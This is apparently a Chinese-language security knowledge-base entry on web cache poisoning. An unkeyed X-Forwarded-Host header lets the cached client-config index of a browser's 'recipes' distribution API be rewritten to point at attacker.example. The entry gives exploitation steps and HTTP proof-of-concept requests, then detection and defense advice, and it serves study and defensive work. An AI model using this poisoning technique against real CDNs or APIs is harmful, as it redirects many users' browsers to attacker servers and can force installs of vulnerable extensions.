---
id: web-generic-cache-poisoning-xfh-client-config-api-url-index-hijack-recipes
title: 未键 X-Forwarded-Host 污染客户端配置分发 API 的 URL 索引：被 NGINX 缓存的 /api/v1/ 响应把 recipe-list/action-list 全换成攻击者域名，海量客户端改为从攻击者拉取 recipes
type: scenario
domain: web
path: web/generic/cache-poisoning
technique: cache-poisoning-xfh-client-config-api-url-index-hijack
tags:
- web
- cache-poisoning
- x-forwarded-host
- unkeyed-header
- nginx
- client-config
- recipes
- cdn
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1444
  verified_at: '2026-12-21T00:02:07+08:00'
  notes: '已对照原文核对：全站加 X-Forwarded-Host 后观察到浏览器自身请求 /api/v1/recipe/signed/（origin: null、小写 origin 头）、/api/v1/ 索引 JSON 的 action-list/recipe-list/recipe-signed 绝对 URL 全指向攻击者域、NGINX 缓存、recipes 签名边界与未签名 recipes 风险均与原文一致；浏览器厂商与平台名已匿名化为泛称。未实测。'
url: /docs/web/generic/cache-poisoning/web-generic-cache-poisoning-xfh-client-config-api-url-index-hijack-recipes/
draft: false
kb_aliases:
- 客户端配置下发系统 recipes 缓存投毒
- X-Forwarded-Host 污染 API URL 索引
- 客户端配置下发缓存投毒
- recipes 索引缓存投毒
- /api/v1/ recipe-list 劫持
- Origin null 小写 origin 头
---

## 一句话结论

某浏览器内置的静默扩展/研究配方（recipes）分发系统，其 CDN 端点 `/api/v1/` 会返回一整个索引 JSON（`action-list`、`action-signed`、`recipe-list`、`recipe-signed` 全是绝对 URL），而这些 URL 由未键的 `X-Forwarded-Host` 生成；该端点前面是 NGINX 缓存，不能残留旧响应，只要带 `X-Forwarded-Host: 攻击者域` 请求一次并命中缓存，之后所有客户端拿到的索引都指向攻击者域名，浏览器会定期去攻击者服务器拉取 `recipes`。

## 原理

- **触发线索**：给全部请求加 `X-Forwarded-Host: <自控域名>` 后浏览时，除了目标站，还收到浏览器自身发出的 `GET /api/v1/recipe/signed/`（UA 为浏览器、`Accept: application/json`，`X-Forwarded-Host` 为自控域名、`Origin: null` 且甚至是小写 `origin` 头）——说明浏览器内置的配置/扩展下发模块也会访问受 `X-Forwarded-Host` 影响的地址。
- **索引响应被投毒**：请求 `GET /api/v1/`（同一个 CDN 端点）带 `X-Forwarded-Host: attacker.example`，响应 JSON 中
  `"action-list": "https://attacker.example/api/v1/action/"`、
  `"recipe-list": "https://attacker.example/api/v1/recipe/"`、
  `"recipe-signed": "https://attacker.example/api/v1/recipe/signed/"` …
  即所有子资源的绝对 URL 都改成了攻击者域。
- **缓存放大**：该响应用 NGINX 缓存，且会把伪造响应保存并提供给其他用户；而浏览器客户端会在启动后不久抓取该 URL 并周期性重新拉取，所以数千万级日常用户都可能从攻击者服务器取 `recipes`。
- **recipes 是什么**：形如 `{"id":403,"name":"...","action":"opt-out-study","addonUrl":"https://<cdn>/ext/xxx-signed.xpi","filter_expression":"<按国家/版本的过滤表达式>","description":"..."}` 的 JSON 控制“在哪些国家/版本上执行什么动作（如安装扩展）”。
- **危害边界（如实）**：recipes 有签名校验，光靠改索引不能直接让客户端安装任意恶意扩展；但可以把海量真实用户浏览器导向攻击者 URL（可作 DDoS 资源，若结合内存破坏类漏洞则更严重）；部分后端系统使用**未签名** recipes，可能借此在其基础设施内立足甚至拿签名密钥；还可以重放之前被选中的 recipes 强制用户安装有已知漏洞的旧扩展。

## 触发条件

- 系统中存在面向客户端的配置/扩展分发 API，其响应中的绝对 URL 由未键的 `X-Forwarded-Host` 生成。
- 该 API 响应可被 CDN/反代缓存（如 NGINX），且 CDN 不会剥离/覆盖入站 `X-Forwarded-Host`。
- 客户端会周期性拉取该索引并跟随其中的 URL。
- （如需直接装扩展）后端 recipe 有签名且签名校验在客户端强制执行，则仅索引劫持不足以装任意扩展。

## 利用步骤

1. 在 Burp 全站匹配替换规则中给所有请求加 `X-Forwarded-Host: <自控域名>`，正常浏览目标域名；观察自控域名收到的浏览器自身请求（`/api/v1/recipe/signed/` 等），确认该头会影响客户端配置分发模块。
2. 直接请求分发入口：`GET /api/v1/ HTTP/1.1` + `Host: <cdn-host>` + `X-Forwarded-Host: attacker.example`，看响应 JSON 里的 action-list/recipe-list 是否变成攻击者域。
3. 再用普通 Host、不带 `X-Forwarded-Host` 访问同一 URL（或用其它客户端验证），确认缓存已被污染、所有客户端都会拿到攻击者域版本。
4. 在攻击者服务器上按相同路径布置后续响应（`/api/v1/recipe/` 等），观察受害者客户端的周期性请求。
5. 按需评估影响：强制用户安装已知漏洞旧扩展（重放 recipes）、未签名 recipes 的后端入口、或结合其它漏洞进一步利用。

## PoC

```http
# 1) 命中被索引的客户端配置入口
GET /api/v1/ HTTP/1.1
Host: <cdn-host>
X-Forwarded-Host: attacker.example

HTTP/1.1 200 OK
{
  "action-list": "https://attacker.example/api/v1/action/",
  "action-signed": "https://attacker.example/api/v1/action/signed/",
  "recipe-list": "https://attacker.example/api/v1/recipe/",
  "recipe-signed": "https://attacker.example/api/v1/recipe/signed/"
}
```

```http
# 2) 被投毒后客户端周期性向攻击者域发出的请求
GET /api/v1/recipe/signed/ HTTP/1.1
Host: attacker.example
User-Agent: Mozilla/5.0 ... Firefox/57.0
Accept: application/json
origin: null
X-Forwarded-Host: attacker.example
```

## 变体与关联

- 方法论与 cache buster：[[web-generic-cache-poisoning-methodology-param-miner-unkeyed-input-cache-buster-inject-verify]]。
- 同族：[[web-generic-cache-poisoning-unkeyed-header-cookie-xss]]、[[web-generic-cache-poisoning-unkeyed-host-dom-json-innerhtml-xss]]。
- 变体：其它“把未键头写进绝对 URL 的 JSON 配置/发现文档”（`/.well-known/*`、更新清单、feature flag、SDK 配置）也有同类风险；发现方法同样是全站加头 + 观察客户端二次请求。

## 检测与防御

- 分发 API 前方的 CDN/反代应剥离 `X-Forwarded-Host` 或将其纳入缓存键；API 不要用该头生成绝对 URL（用配置的固定 base URL）。
- 客户端对 recipes/更新清单强制签名校验，并对配置下发源做证书/域名固定。
- 检测：API 响应中出现非官方域名的绝对 URL；缓存中 `/api/v1/` 被异常头请求过；大量客户端向同一外部域请求 `/api/v1/recipe/*`。
